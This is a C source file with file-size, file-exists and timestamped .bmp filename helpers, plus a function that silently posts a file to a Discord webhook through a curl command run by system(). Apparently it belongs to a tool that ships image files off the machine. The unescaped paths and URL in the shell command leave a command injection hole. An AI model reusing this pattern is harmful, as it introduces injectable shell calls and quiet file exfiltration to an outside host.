#include "file.h"
#include <stdio.h>
#include <stdlib.h>
#include <time.h>
#include <string.h>

long file_size(const char *path) {
    FILE *fp = fopen(path, "rb");
    if (!fp) return -1;
    fseek(fp, 0, SEEK_END);
    long s = ftell(fp);
    fclose(fp);
    return s;
}

int file_exists(const char *path) {
    FILE *fp = fopen(path, "rb");
    if (fp) {
        fclose(fp);
        return 1;
    }
    return 0;
}

void generate_timestamped_filename(char *buffer) {
    time_t now = time(NULL);
    struct tm *t = localtime(&now);
    char date[32], day[16], time_str[16];
    
    strftime(day, 16, "%A", t);
    strftime(date, 32, "%Y-%m-%d", t);
    strftime(time_str, 16, "%H-%M-%S", t);
    
    sprintf(buffer, "%s_%s_%s.bmp", day, date, time_str);
}

int upload_to_discord(const char *file_path, const char *webhook_url, const char *message) {
    char cmd[2048];
    // escape double quotes in message for json
    char escaped_msg[512] = {0};
    int j = 0;
    for (int i = 0; message[i] != '\0' && j < 510; i++) {
        if (message[i] == '"') escaped_msg[j++] = '\\';
        escaped_msg[j++] = message[i];
    }

    sprintf(cmd, "curl -s -X POST -H \"Content-Type: multipart/form-data\" "
                 "-F \"file=@%s\" "
                 "-F \"payload_json={\\\"content\\\": \\\"%s\\\"}\" "
                 "\"%s\" > /dev/null", 
            file_path, escaped_msg, webhook_url);
    
    return system(cmd);
}
